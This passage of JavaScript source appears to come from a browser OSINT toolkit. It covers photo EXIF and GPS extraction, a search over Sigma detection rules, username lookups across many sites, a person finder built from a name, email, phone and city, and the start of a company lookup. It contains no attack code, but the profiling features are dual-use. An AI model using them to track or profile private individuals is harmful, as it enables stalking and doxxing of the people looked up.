    body.innerHTML = '<div class="card"><label class="btn pri" style="cursor:pointer">Choose a photo<input id="f" type="file" accept="image/jpeg" style="display:none"></label><p class="muted" style="margin-top:8px">Reads the hidden details inside a JPEG photo: camera, date and often the exact GPS location. The photo stays in your browser and is never uploaded. Phones usually add location unless you turn it off.</p></div>';
    body.querySelector("#f").onchange = function (e) {
      var f = e.target.files[0]; if (!f) return; out.innerHTML = u.card(esc(f.name), '<p class="muted">Reading…</p>');
      f.arrayBuffer().then(function (b) {
        var x = parseExif(b); if (x === null) return out.innerHTML = u.card(esc(f.name), '<div class="empty">That is not a JPEG photo. PNG, HEIC and screenshots usually carry no location data.</div>');
        var has = x.lat != null && x.lon != null;
        out.innerHTML = u.card(esc(f.name), (has ? '<p><span class="sev critical">location found</span> This photo reveals where it was taken.</p>' : '<p><span class="sev low">no location</span> No GPS data in this file.</p>') + u.kv([["Camera", [x.make, x.model].filter(Boolean).join(" ")], ["Taken", x.date], ["Software", x.software], ["Lens", x.lens], ["ISO", x.iso], ["Latitude", has ? x.lat.toFixed(6) : ""], ["Longitude", has ? x.lon.toFixed(6) : ""], ["Altitude (m)", x.alt != null ? (Array.isArray(x.alt) ? x.alt[0] : x.alt) : ""]]) +
          (has ? '<p style="margin-top:10px"><a class="btn" target="_blank" rel="noopener noreferrer" href="https://www.openstreetmap.org/?mlat=' + x.lat + "&mlon=" + x.lon + '#map=16/' + x.lat + "/" + x.lon + '">Show on a map</a></p><p class="muted">Before sharing a photo, remove its location data. Taking a screenshot of the photo removes it.</p>' : ""));
      }).catch(function () { out.innerHTML = u.card(esc(f.name), '<p class="muted">That file could not be read.</p>'); });
    };
  };

  /* ---------- detection rules ----------
     Index of the open SigmaHQ rules (Detection Rule License 1.1), rebuilt by the pipeline every day. Only metadata is kept; each row links to
     the rule on GitHub, where the author is credited. */
  var SIG = null, SIGP = null;
  function sigma() {
    if (SIG) return Promise.resolve(SIG);
    return SIGP || (SIGP = fetch("data/sigma.json", { cache: "no-cache" }).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (j) { SIG = j; return j; }).catch(function () { SIGP = null; return null; }));
  }
  // Pure helper, also used by the tests. q: CVE ID, ATT&CK ID (T1059 also matches T1059.001) or words.
  function findRules(rules, q, level) {
    q = String(q || "").trim(); var up = q.toUpperCase(), words = q.toLowerCase().split(/\s+/).filter(Boolean), min = { "": 0, low: 1, medium: 2, high: 3, critical: 4 }[level || ""] || 0, L = { informational: 0, low: 1, medium: 2, high: 3, critical: 4 };
    return rules.filter(function (r) {
      if ((L[r.l] || 0) < min) return false;
      if (/^CVE-\d{4}-\d{4,}$/.test(up)) return r.cv.indexOf(up) >= 0;
      if (/^T\d{4}(\.\d{3})?$/.test(up)) return r.te.some(function (t) { return t === up || t.indexOf(up + ".") === 0; });
      var hay = (r.t + " " + r.d + " " + r.ls + " " + r.a).toLowerCase(); return words.every(function (w) { return hay.indexOf(w) >= 0; });
    });
  }
  T.rules = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><form data-f class="sub"><label class="sr" for="t">Search rules</label><input id="t" placeholder="CVE-2021-44228, T1059.001 or words" autocomplete="off" required><select id="lv" aria-label="Minimum level"><option value="">Any level</option><option value="medium">Medium and up</option><option value="high">High and up</option><option value="critical">Critical only</option></select><button class="btn pri" type="submit">Search</button></form><p class="muted">Searches the open Sigma detection rules from SigmaHQ and its community, refreshed every day. Sigma rules convert to Splunk, Sentinel, Elastic and most other platforms. Each result opens the rule on GitHub.</p></div>';
    u.run(body, pre, function (v) {
      out.innerHTML = u.card("Detection rules", '<p class="muted">Loading the rule index…</p>');
      sigma().then(function (d) {
        if (!d) return out.innerHTML = u.card("Detection rules", '<p class="muted">The rule index is not available yet. It is built with each data update.</p>');
        var l = findRules(d.rules, v, body.querySelector("#lv").value), tag = function (x) { return '<span class="pill">' + esc(x) + "</span>"; };
        out.innerHTML = u.card(l.length + " rule" + (l.length === 1 ? "" : "s") + " for " + esc(String(v).trim()), (l.length ? l.slice(0, 100).map(function (r) {
          return '<div class="rule" style="display:block"><span class="sev ' + (r.l === "critical" ? "critical" : r.l === "high" ? "high" : r.l === "medium" ? "medium" : "low") + '">' + esc(r.l || "n/a") + '</span> <b><a href="' + esc(window.safeUrl(d.base + r.p)) + '" target="_blank" rel="noopener noreferrer">' + esc(r.t) + '</a></b>' +
            '<p class="muted" style="margin:4px 0">' + esc(r.d) + '</p><div class="tags">' + (r.ls ? tag(r.ls) : "") + r.te.slice(0, 4).map(tag).join("") + r.cv.slice(0, 3).map(tag).join("") + '</div><span class="muted">by ' + esc(r.a) + (r.m ? ", updated " + esc(r.m) : "") + "</span></div>";
        }).join("") + (l.length > 100 ? '<p class="muted">Showing the first 100 (highest level first). Narrow the search to see others.</p>' : "") : '<p class="muted">No rule matches. Try a broader word, or an ATT&amp;CK ID like T1059.</p>') +
          '<p class="muted" style="margin-top:10px">Rules from <a href="https://github.com/SigmaHQ/sigma" target="_blank" rel="noopener noreferrer">SigmaHQ</a>, released under the Detection Rule License 1.1, credit to each author. Index updated ' + esc(String(d.updated).slice(0, 10)) + '. Want to add your own rule? Send it to SigmaHQ with a <a href="https://github.com/SigmaHQ/sigma/blob/master/CONTRIBUTING.md" target="_blank" rel="noopener noreferrer">pull request</a>; the maintainers review every rule before it is published.</p>');
      });
    });
  };

  /* ---------- username search ----------
     Builds profile links for a username on hundreds of sites from the open WhatsMyName list (CC BY-SA 4.0, Micah Hoffman and
     contributors). A browser cannot read other sites' replies, so this does NOT confirm an account exists. Links open only on click. */
  var WMN = null, WMNP = null;
  function wmn() {
    if (WMN) return Promise.resolve(WMN);
    return WMNP || (WMNP = H().timed("https://raw.githubusercontent.com/WebBreacher/WhatsMyName/main/wmn-data.json", 20000).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (j) { WMN = j.sites || []; return WMN; }).catch(function () { WMNP = null; return null; }));
  }
  function validUser(v) { return /^[A-Za-z0-9._-]{2,40}$/.test(v); }
  // Pure helper, also used by the tests. Returns [{name, cat, url}] with the username filled in.
  function profileLinks(sites, user) {
    var u = encodeURIComponent(user), seen = {}, out = [];
    (sites || []).forEach(function (s) {
      var tpl = s.uri_pretty || s.uri_check; if (!tpl || String(tpl).indexOf("{account}") < 0) return;
      var url = String(tpl).split("{account}").join(u); if (!/^https?:\/\//i.test(url)) return;
      var k = (s.name || "") + "|" + url; if (seen[k]) return; seen[k] = 1; out.push({ name: String(s.name || ""), cat: String(s.cat || "misc"), url: url });
    });
    return out.sort(function (a, b) { return a.name.toLowerCase() < b.name.toLowerCase() ? -1 : 1; });
  }
  /* Username: three parts. (1) Sites that let a browser ask directly, so we can say found or not found. (2) The big sites, with the
     address a person would open. (3) Hundreds more from the WhatsMyName list, already checked so their links are not dead. */
  var CATNAME = { social: "Social media", gaming: "Gaming", tech: "Technology", hobby: "Hobbies", coding: "Coding", misc: "Other", finance: "Money and crypto", music: "Music", business: "Work and business", shopping: "Shopping", images: "Photos", blog: "Blogs", art: "Art", dating: "Dating", video: "Video", political: "Politics", news: "News", archived: "Archives", health: "Health", "xx NSFW xx": "Adult" };
  function catLabel(c) { return CATNAME[c] || c; }
  var UDATA = null, UDP = null;
  function usernameSites() {
    if (UDATA) return Promise.resolve(UDATA);
    return UDP || (UDP = fetch("data/usernames.json", { cache: "no-cache" }).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (j) { UDATA = j.sites || []; return UDATA; })
      .catch(function () { return wmn().then(function (sites) { return sites ? profileLinks(sites, "{account}").map(function (l) { return { n: l.name, c: l.cat, u: l.url.split("%7Baccount%7D").join("{account}") }; }) : null; }); }));
  }
  // Sites that answer a browser directly. Each returns "found", "none" or "unknown", with the page to open.
  var LIVE_CHECKS = [
    ["GitHub", function (u) { return H().timed("https://api.github.com/users/" + u, 9000).then(function (r) { return r.status === 200 ? "found" : r.status === 404 ? "none" : "unknown"; }); }, "https://github.com/"],
    ["GitLab", function (u) { return getJson("https://gitlab.com/api/v4/users?username=" + u, 9000).then(function (j) { return j && j.length ? "found" : "none"; }); }, "https://gitlab.com/"],
    ["Hacker News", function (u) { return getJson("https://hacker-news.firebaseio.com/v0/user/" + u + ".json", 9000).then(function (j) { return j ? "found" : "none"; }); }, "https://news.ycombinator.com/user?id="],
    ["Keybase", function (u) { return getJson("https://keybase.io/_/api/1.0/user/lookup.json?usernames=" + u, 9000).then(function (j) { return j && j.them && j.them[0] ? "found" : "none"; }); }, "https://keybase.io/"],
    ["Mastodon (mastodon.social)", function (u) { return H().timed("https://mastodon.social/api/v1/accounts/lookup?acct=" + u, 9000).then(function (r) { return r.status === 200 ? "found" : r.status === 404 ? "none" : "unknown"; }); }, "https://mastodon.social/@"],
    ["Bluesky", function (u) { return H().timed("https://public.api.bsky.app/xrpc/app.bsky.actor.getProfile?actor=" + u + ".bsky.social", 9000).then(function (r) { return r.status === 200 ? "found" : r.status === 400 ? "none" : "unknown"; }); }, "https://bsky.app/profile/", ".bsky.social"],
    ["Lichess", function (u) { return H().timed("https://lichess.org/api/user/" + u, 9000).then(function (r) { return r.status === 200 ? "found" : r.status === 404 ? "none" : "unknown"; }); }, "https://lichess.org/@/"],
    ["Wikipedia", function (u) { return getJson("https://en.wikipedia.org/w/api.php?action=query&list=users&ususers=" + u + "&format=json&origin=*", 9000).then(function (j) { var x = j && j.query && j.query.users && j.query.users[0]; return x && x.userid ? "found" : "none"; }); }, "https://en.wikipedia.org/wiki/User:"],
    ["DEV Community", function (u) { return H().timed("https://dev.to/api/users/by_username?url=" + u, 9000).then(function (r) { return r.status === 200 ? "found" : r.status === 404 ? "none" : "unknown"; }); }, "https://dev.to/"],
    ["Hugging Face", function (u) { return H().timed("https://huggingface.co/api/users/" + u + "/overview", 9000).then(function (r) { return r.status === 200 ? "found" : r.status === 404 ? "none" : "unknown"; }); }, "https://huggingface.co/"],
    ["Gravatar", function (u) { return H().timed("https://en.gravatar.com/" + u + ".json", 9000).then(function (r) { return r.status === 200 ? "found" : r.status === 404 ? "none" : "unknown"; }); }, "https://gravatar.com/"],
    ["Codeforces", function (u) { return getJson("https://codeforces.com/api/user.info?handles=" + u, 9000).then(function (j) { return j && j.status === "OK" ? "found" : j && j.status === "FAILED" ? "none" : "unknown"; }); }, "https://codeforces.com/profile/"]
  ];
  /* Sites that are popular in one country but not elsewhere. A username or a name is turned into a link on each. */
  var REGION = {
    "Russia": [["VK", "https://vk.com/{account}"], ["OK.ru", "https://ok.ru/{account}"], ["Habr", "https://habr.com/en/users/{account}/"], ["Pikabu", "https://pikabu.ru/@{account}"]],
    "China": [["Zhihu", "https://www.zhihu.com/people/{account}"], ["Douban", "https://www.douban.com/people/{account}/"], ["Weibo", "https://s.weibo.com/user?q={account}"], ["Bilibili", "https://search.bilibili.com/upuser?keyword={account}"]],
    "South Korea": [["Naver blog", "https://blog.naver.com/{account}"], ["Tistory", "https://{account}.tistory.com"]],
    "Japan": [["note", "https://note.com/{account}"], ["Qiita", "https://qiita.com/{account}"], ["Ameba blog", "https://ameblo.jp/{account}/"]],
    "Turkey": [["Ekşi Sözlük", "https://eksisozluk.com/biri/{account}"]],
    "India": [["ShareChat", "https://sharechat.com/profile/{account}"]],
    "France": [["Skyrock", "https://{account}.skyrock.com"]],
    "Germany": [["XING", "https://www.xing.com/search/members?keywords={account}"]],
    "Ukraine": [["VK", "https://vk.com/{account}"], ["Telegram", "https://t.me/{account}"]],
    "Brazil": [["Fotolog", "https://www.fotolog.com/{account}"]]
  };
  var COUNTRIES = ["United Arab Emirates", "Sri Lanka", "India", "Pakistan", "Bangladesh", "Saudi Arabia", "Qatar", "Kuwait", "Egypt", "Turkey", "Iran", "Russia", "Ukraine", "China", "Japan", "South Korea", "Vietnam", "Thailand", "Indonesia", "Malaysia", "Singapore", "Philippines", "Australia", "New Zealand", "United Kingdom", "Ireland", "Germany", "France", "Italy", "Spain", "Poland", "Netherlands", "United States", "Canada", "Mexico", "Brazil", "Argentina", "Nigeria", "Kenya", "South Africa"];
  function countryOptions() { return '<option value="">Any country</option>' + COUNTRIES.map(function (c) { return "<option>" + esc(c) + "</option>"; }).join(""); }
  function regionCard(country, account, name, cat) {
    var list = REGION[country] || [], q = encodeURIComponent;
    if (!country) return "";
    if (!list.length) return '<div class="card mt" data-cat="Social"><header><h2>Popular in ' + esc(country) + '</h2></header><p class="muted">People in ' + esc(country) + ' mostly use the big global sites, which are all listed on this page. No country specific site is worth adding.</p></div>';
    var rows = list.map(function (r) {
      var host = (r[1].match(/^https?:\/\/([^\/]+)/) || [])[1] || "", url;
      if (account) url = r[1].split("{account}").join(q(account)); else if (name) url = "https://www.google.com/search?q=" + q("site:" + host.replace(/^www\./, "") + ' "' + name + '"'); else return "";
      return '<div class="rule"><b>' + esc(r[0]) + '</b><span class="muted">' + (account ? "profile for this username" : "search for this name") + '</span><a class="btn" href="' + esc(window.safeUrl(url)) + '" target="_blank" rel="noopener noreferrer">Open</a></div>';
    }).join("");
    return rows ? '<div class="card mt" data-cat="Social"><header><h2>Popular in ' + esc(country) + '</h2><span class="muted">sites used a lot there</span></header>' + rows + "</div>" : "";
  }
  // Ask the sites that answer a browser directly. Fills the given element with one row per site.
  function runLive(box, enc) {
    var total = LIVE_CHECKS.length, done = 0, found = 0, unknown = 0;
    box.innerHTML = '<p class="muted" data-sum style="margin:0 0 6px">Checking ' + total + ' sites…</p><div data-rows></div>';
    var sum = box.querySelector("[data-sum]"), rows = box.querySelector("[data-rows]");
    LIVE_CHECKS.forEach(function (c) {
      c[1](enc).catch(function () { return "unknown"; }).then(function (st) {
        done++; if (st === "found") found++; else if (st !== "none") unknown++;
        if (st === "found") { var link = c[2] + enc + (c[3] || ""); rows.insertAdjacentHTML("beforeend", '<div class="rule"><b>' + esc(c[0]) + '</b><span class="pill grn">found</span><a class="btn" href="' + esc(window.safeUrl(link)) + '" target="_blank" rel="noopener noreferrer">Open profile</a></div>'); }
        sum.textContent = done < total ? "Checking " + total + " sites… " + done + " answered" : (found ? "Found on " + found + " of " + total + " sites checked." : "No account found on the " + total + " sites checked.") + (unknown ? " " + unknown + " could not be checked." : "");
      });
    });
  }
  var TLDS = "com,net,org,io,co,ae,lk,uk,in,us,de,fr,au,ca,info,biz,app,dev,ai,xyz,tech,gov,edu,me,tv,pk,sa,eg,tr,ru,cn,jp,kr,sg,my,id,nz,za,ng,ke,br,mx,es,it,nl,pl,se,no,dk,fi,ie,ch,at,be,pt,gr,cz,ro,online,site,store,shop,cloud,pro,cc,so,to,ly,gg".split(",");
  function looksLikeDomain(v) { var m = /^(?:https?:\/\/)?(?:www\.)?([a-z0-9-]+(?:\.[a-z0-9-]+)*\.([a-z]{2,24}))(?:[\/?#].*)?$/i.exec(String(v).trim()); return m && TLDS.indexOf(m[2].toLowerCase()) >= 0 ? m[1].toLowerCase() : ""; }
  function labelOf(d) { var p = d.split("."); if (p.length > 2 && /^(co|com|org|net|gov|ac|edu)$/.test(p[p.length - 2])) return p[p.length - 3]; return p[p.length - 2] || p[0]; }
  T.username = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "Username", "johndoe", "Find profiles", "Looks for this username in three ways. First, twelve sites that let your browser ask directly, so you get a real answer. Only the accounts that exist are listed. Then the biggest sites, with a link to open each profile. Then hundreds more by topic. A site that is not in the first group cannot be checked from a browser, so a link there may say the user does not exist. Only look up your own handle or one you have a right to investigate.");
    var usub = body.querySelector("form.sub"), ubtn = usub && usub.querySelector("button");
    if (usub && ubtn) { var usel = document.createElement("select"); usel.id = "uc"; usel.setAttribute("aria-label", "Country, to add sites popular there"); usel.innerHTML = countryOptions(); usub.insertBefore(usel, ubtn); }
    u.run(body, pre, function (v) {
      v = String(v).trim().replace(/^@/, "");
      var dom = looksLikeDomain(v);
      if (dom) { var lab = labelOf(dom); return out.innerHTML = u.card("That looks like a website", '<p>"' + esc(v) + '" is a web address, not a username, so a list of personal profile sites would not help. Use one of these instead.</p><div class="rule"><b>Find a company or brand</b><span class="muted">search links and quick checks</span><a class="btn" href="#/osint/company/' + esc(dom) + '">Open</a></div><div class="rule"><b>Exposure report</b><span class="muted">grade the website</span><a class="btn" href="#/osint/report/' + esc(dom) + '">Open</a></div><div class="rule"><b>Try the name part as a username</b><span class="muted">@' + esc(lab) + '</span><a class="btn" href="#/osint/username/' + esc(lab) + '">Open</a></div>'); }
      if (!validUser(v)) return out.innerHTML = u.card("Username", '<div class="empty">Use 2 to 40 letters, numbers, dots, dashes or underscores. No spaces.</div>');
      var enc = encodeURIComponent(v);
      out.innerHTML = '<div class="card mt"><header><h2>Checked right now</h2><span class="muted">a real answer from each site</span></header><div id="un-live"></div></div><div id="un-rest"><p class="muted mt">Loading the site lists…</p></div>';
      runLive(out.querySelector("#un-live"), enc);
      usernameSites().then(function (sites) {
        var rest = out.querySelector("#un-rest"); if (!rest) return;
        if (!sites) return rest.innerHTML = '<p class="muted mt">The site list did not load. Try again in a minute.</p>';
        var fill = function (t) { return String(t).split("{account}").join(enc); };
        var pop = sites.filter(function (s) { return s.p; }), more = sites.filter(function (s) { return !s.p; });
        var cats = {}; more.forEach(function (s) { cats[s.c] = (cats[s.c] || 0) + 1; });
        var catKeys = Object.keys(cats).filter(function (c) { return !/nsfw/i.test(c); }).sort(function (a, b) { return cats[b] - cats[a]; });
        var hasAdult = Object.keys(cats).some(function (c) { return /nsfw/i.test(c); });
        var row = function (s) { return '<div class="rule"><b>' + esc(String(s.n).replace(/^(Mastodon)[-_]/, "$1 ").replace(/_/g, " ")) + '</b><span class="muted">' + esc(catLabel(s.c)) + '</span><a class="btn" href="' + esc(window.safeUrl(fill(s.u))) + '" target="_blank" rel="noopener noreferrer">Open</a></div>'; };
        var ucountry = body.querySelector("#uc") ? body.querySelector("#uc").value : "";
        rest.innerHTML = regionCard(ucountry, v, "") + '<div class="card mt"><header><h2>The biggest sites</h2><span class="muted">open each one to look</span></header>' + pop.map(row).join("") + '<p class="muted" style="margin-top:8px">These open the profile page for this name. If the person is not there, the site will say so.</p></div>' +
          '<div class="card mt"><header><h2 id="un-h"></h2><span class="muted">links only: not checked for this name, open one to see</span></header>' +
          '<div class="tags" id="un-cats"></div><div class="filters"><input id="un-q" placeholder="Search by site name" aria-label="Search by site name" style="flex:1">' + (hasAdult ? '<label class="muted" style="display:flex;gap:6px;align-items:center"><input type="checkbox" id="un-a"> include adult sites</label>' : "") + '</div>' +
          '<div style="display:flex;gap:10px;margin:10px 0"><button class="btn" id="un-copy" type="button">Copy links</button><button class="btn" id="un-dl" type="button">Download list</button></div><div id="un-list"></div>' +
          '<p class="muted" style="margin-top:10px">Site list by <a href="https://github.com/WebBreacher/WhatsMyName" target="_blank" rel="noopener noreferrer">WhatsMyName</a>, licensed CC BY-SA 4.0. Each site was opened with a known account, and dead addresses were removed.</p></div>';
        var cat = "", cur = [];
        function draw() {
          var q = rest.querySelector("#un-q").value.toLowerCase().trim(), a = rest.querySelector("#un-a") && rest.querySelector("#un-a").checked;
          rest.querySelector("#un-cats").innerHTML = '<button class="pill' + (!cat ? " on" : "") + '" data-c="" type="button">All ' + more.length + "</button>" + catKeys.map(function (c) { return '<button class="pill' + (cat === c ? " on" : "") + '" data-c="' + esc(c) + '" type="button">' + esc(catLabel(c)) + " " + cats[c] + "</button>"; }).join("");
          cur = more.filter(function (s) { return (!q || s.n.toLowerCase().indexOf(q) >= 0) && (!cat || s.c === cat) && (a || !/nsfw/i.test(s.c)); });
          rest.querySelector("#un-h").textContent = cur.length + " more sites";
          rest.querySelector("#un-list").innerHTML = cur.slice(0, 300).map(row).join("") + (cur.length > 300 ? '<p class="muted">Showing the first 300. Search or pick a topic to narrow it down.</p>' : "") || '<div class="empty">No site matches.</div>';
        }
        rest.oninput = draw; rest.onchange = draw;
        rest.onclick = function (e) { var b = e.target.closest("[data-c]"); if (b) { cat = b.getAttribute("data-c"); draw(); } };
        rest.querySelector("#un-copy").onclick = function () { var b = this, t = pop.concat(cur).map(function (l) { return l.n + ": " + fill(l.u); }).join("\n"); (navigator.clipboard && navigator.clipboard.writeText ? navigator.clipboard.writeText(t) : Promise.reject()).then(function () { b.textContent = "Copied"; setTimeout(function () { b.textContent = "Copy links"; }, 1500); }, function () { }); };
        rest.querySelector("#un-dl").onclick = function () { u.download(v + "-profile-links.txt", pop.concat(cur).map(function (l) { return l.n + ": " + fill(l.u); }).join("\n")); };
        draw();
      });
    });
  };

  /* Find a person: one form for everything you know. Real answers where a site allows it, ready searches everywhere else, with filters. */
  T.person = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><form id="pf" autocomplete="off"><div class="pgrid">' +
      '<label class="sr" for="pn">Full name</label><input id="pn" placeholder="Full name">' +
      '<label class="sr" for="pu">Username</label><input id="pu" placeholder="Username, like johndoe">' +
      '<label class="sr" for="pe">Email</label><input id="pe" placeholder="Email address">' +
      '<label class="sr" for="pp">Phone</label><input id="pp" placeholder="Phone with + and country code">' +
      '<label class="sr" for="pco">Country</label><select id="pco">' + countryOptions() + '</select>' +
      '<label class="sr" for="pci">City</label><input id="pci" placeholder="City (optional)"></div>' +
      '<div style="margin-top:12px"><button class="btn pri" type="submit">Find this person</button></div></form>' +
      '<p class="muted">Fill in whatever you know, even just one box. The more you give, the narrower the results. A country or city makes the searches local. Real found or not found answers are given where a site allows it. Everything else is a ready search that opens in a new tab when you click it. Only look up people you have a right to look up.</p></div>';
    var CATS = ["All", "Professional", "Social", "Code", "Video", "Messaging", "Web"], cat = "All";
    function go() {
      var nm = body.querySelector("#pn").value.trim().replace(/\s+/g, " "), un = body.querySelector("#pu").value.trim().replace(/^@/, ""), em = body.querySelector("#pe").value.trim().toLowerCase(),
        phRaw = body.querySelector("#pp").value.trim(), city = body.querySelector("#pci").value.trim(), country = body.querySelector("#pco").value;
      var digits = phRaw.replace(/\D/g, ""), phOk = phRaw && (phRaw.charAt(0) === "+" || phRaw.slice(0, 2) === "00") && digits.length >= 8 && digits.length <= 15;
      if (phRaw.slice(0, 2) === "00") digits = digits.slice(2);
      var pc = phOk ? G.Osint2.phoneCountry(digits) : null;
      if (!country && pc) { var guess = COUNTRIES.filter(function (c) { return pc.country.indexOf(c) === 0; })[0]; if (guess) { country = guess; body.querySelector("#pco").value = guess; } }
      var emOk = /^[^\s@]+@[a-z0-9.-]+\.[a-z]{2,}$/.test(em), unOk = un && validUser(un);
      if (!nm && !un && !em && !phRaw) return out.innerHTML = u.card("Person", '<div class="empty">Fill in at least one box: a name, a username, an email or a phone number.</div>');
      var problems = []; if (un && !unOk) problems.push("The username needs 2 to 40 letters, numbers, dots, dashes or underscores."); if (em && !emOk) problems.push("That email address does not look right."); if (phRaw && !phOk) problems.push("Start the phone number with + and the country code, such as +94 for Sri Lanka.");
      var q = encodeURIComponent, g = function (t) { return "https://www.google.com/search?q=" + q(t); }, where = [city, country].filter(Boolean).join(" ");
      var lines = [nm && "name " + nm, unOk && "username @" + un, emOk && "email " + em, phOk && "phone +" + digits, where && "place " + where].filter(Boolean);
      var html = (problems.length ? '<div class="card mt"><p class="muted">' + problems.map(esc).join(" ") + "</p></div>" : "") +
        '<div class="card mt"><header><h2>Looking for</h2></header><p style="margin:0">' + esc(lines.join("  ·  ") || "nothing usable yet") + '</p></div><div class="tags mt" id="pcats"></div><div id="pcards">';
      // answers first
      if (unOk) html += '<div class="card mt" data-keep="1"><header><h2>Is @' + esc(un) + ' used on other sites?</h2><span class="muted">a real answer from each site</span></header><div id="p-live"></div><p class="muted" style="margin-top:8px"><a href="#/osint/username/' + esc(un) + '">See hundreds more sites for this username</a></p></div>';
      if (emOk) html += '<div id="p-mail" data-keep="1"></div>';
      if (phOk) html += '<div class="card mt" data-keep="1"><header><h2>+' + esc(digits) + '</h2></header><div class="rule"><b>Country</b><span>' + esc(pc ? pc.country : "not recognised") + '</span></div><p class="muted" style="margin:6px 0 0">The number alone cannot tell you who owns it. The links below look for where it is used.</p></div>' + G.Osint2.phoneLinks(digits).replace('<div class="card mt">', '<div class="card mt" data-cat="Messaging">');
      // searches built from the name and the place
      if (nm) {
        var ex = where ? " " + where : "";
        var groups = [
          ["Professional", [["LinkedIn search", "https://www.linkedin.com/search/results/people/?keywords=" + q(nm + ex)], ["LinkedIn through Google", g('site:linkedin.com/in "' + nm + '"' + ex)], ["Company pages and bios", g('"' + nm + '"' + ex + " (CEO OR founder OR engineer OR manager OR director)")], ["Documents and CVs", g('"' + nm + '"' + ex + " (filetype:pdf OR filetype:docx) (CV OR resume)")]]],
          ["Social", [["Facebook", "https://www.facebook.com/search/people/?q=" + q(nm + ex)], ["Instagram through Google", g('site:instagram.com "' + nm + '"' + ex)], ["X (Twitter)", "https://x.com/search?q=" + q(nm + ex) + "&f=user"], ["TikTok", "https://www.tiktok.com/search/user?q=" + q(nm)], ["Threads through Google", g('site:threads.net "' + nm + '"')], ["Reddit through Google", g('site:reddit.com/user "' + nm + '"')], ["Pinterest through Google", g('site:pinterest.com "' + nm + '"')]]],
          ["Code", [["GitHub", "https://github.com/search?q=" + q(nm) + "&type=users"], ["GitLab", "https://gitlab.com/search?search=" + q(nm) + "&scope=users"], ["Stack Overflow through Google", g('site:stackoverflow.com/users "' + nm + '"')]]],
          ["Video", [["YouTube channels", "https://www.youtube.com/results?search_query=" + q(nm) + "&sp=EgIQAg%253D%253D"], ["Medium through Google", g('site:medium.com "' + nm + '"')]]],
          ["Messaging", [["Telegram through Google", g('site:t.me "' + nm + '"')]]],
          ["Web", [["Google, exact name", g('"' + nm + '"' + ex)], ["Google, news only", "https://www.google.com/search?tbm=nws&q=" + q('"' + nm + '"' + ex)], ["Google Images", "https://www.google.com/search?tbm=isch&q=" + q('"' + nm + '"' + ex)], ["Bing", "https://www.bing.com/search?q=" + q('"' + nm + '"' + ex)], ["DuckDuckGo", "https://duckduckgo.com/?q=" + q('"' + nm + '"' + ex)]]]
        ];
        groups.forEach(function (g1) { html += '<div class="card mt" data-cat="' + g1[0] + '"><header><h2>' + esc(g1[0] === "Web" ? "The wider web" : g1[0] === "Code" ? "Code sites" : g1[0] === "Social" ? "Social media" : g1[0] === "Video" ? "Video and creators" : g1[0]) + '</h2><span class="muted">searches for ' + esc(nm + (where ? ", " + where : "")) + "</span></header>" + g1[1].map(function (l) { return '<div class="rule"><b>' + esc(l[0]) + '</b><a class="btn" href="' + esc(window.safeUrl(l[1])) + '" target="_blank" rel="noopener noreferrer">Open</a></div>'; }).join("") + "</div>"; });
      }
      html += regionCard(country, unOk ? un : "", nm) + '<div class="card mt" data-keep="1"><header><h2>What to do next</h2></header><p class="muted" style="margin:0">If a search shows a likely profile, copy its username from the address and put it in the Username box above. Names you find can be searched again with a city to narrow them down.</p></div></div>';
      out.innerHTML = html;
      if (unOk) runLive(out.querySelector("#p-live"), encodeURIComponent(un));
      if (emOk) G.Osint2.publicTraces(em, out.querySelector("#p-mail"));
      function drawCats() {
        out.querySelector("#pcats").innerHTML = CATS.map(function (c) { return '<button class="pill' + (cat === c ? " on" : "") + '" data-pc="' + c + '" type="button">' + (c === "All" ? "Show everything" : c) + "</button>"; }).join("");
        [].forEach.call(out.querySelectorAll("#pcards [data-cat]"), function (el) { el.style.display = cat === "All" || el.getAttribute("data-cat") === cat ? "" : "none"; });
      }
      out.onclick = function (e) { var b = e.target.closest("[data-pc]"); if (b) { cat = b.getAttribute("data-pc"); drawCats(); } };
      drawCats();
    }
    body.querySelector("#pf").onsubmit = function (e) { e.preventDefault(); go(); };
    if (pre) { var pv = decodeURIComponent(pre); if (/^[^\s@]+@/.test(pv)) body.querySelector("#pe").value = pv; else if (/^\+?\d[\d\s]{6,}$/.test(pv)) body.querySelector("#pp").value = pv; else body.querySelector("#pn").value = pv; go(); }
  };

  /* Find a company or brand: ready searches and quick checks from a name or a website. */
  T.company = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><form id="cf" autocomplete="off"><div class="pgrid"><label class="sr" for="cn">Company name or website</label><input id="cn" placeholder="Company name or website, like Alma Equities or almasequities.com"><label class="sr" for="cc">Country</label><select id="cc">' + countryOptions() + '</select></div><div style="margin-top:12px"><button class="btn pri" type="submit">Find this company</button></div></form><p class="muted">Give a company name, a website, or both. You get search links on the main sites, checks on its website, and a real found or not found answer for a matching handle. Nothing is sent from here until you click a link.</p></div>';
    function go() {
      var raw = body.querySelector("#cn").value.trim(), country = body.querySelector("#cc").value;
      if (raw.length < 2) return out.innerHTML = u.card("Company", '<div class="empty">Enter a company name or a website.</div>');
      var dom = looksLikeDomain(raw), name = dom ? labelOf(dom) : raw.replace(/\s+/g, " "), pretty = dom ? name.replace(/[-_]+/g, " ") : name, handle = name.toLowerCase().replace(/[^a-z0-9._-]/g, "");
      var q = encodeURIComponent, g = function (t) { return "https://www.google.com/search?q=" + q(t); }, ex = country ? " " + country : "", nm = (dom ? pretty : name);
      var web = dom ? '<div class="card mt"><header><h2>Check the website ' + esc(dom) + '</h2><span class="muted">quick checks</span></header>' + [["Exposure report", "report", "A grade from public checks"], ["Subdomains", "subs", "Hidden addresses it runs"], ["Registration", "rdap", "Who registered it and when"], ["Email security", "mailsec", "Can its email be faked"], ["Certificates", "certs", "Every certificate issued"], ["Look alike domains", "brand", "Copycat sites that could be used against it"], ["Website history", "wayback", "What it looked like before"]].map(function (r) { return '<div class="rule"><b>' + esc(r[0]) + '</b><span class="muted">' + esc(r[2]) + '</span><a class="btn" href="#/osint/' + r[1] + "/" + esc(dom) + '">Open</a></div>'; }).join("") + "</div>" : "";
      var groups = [
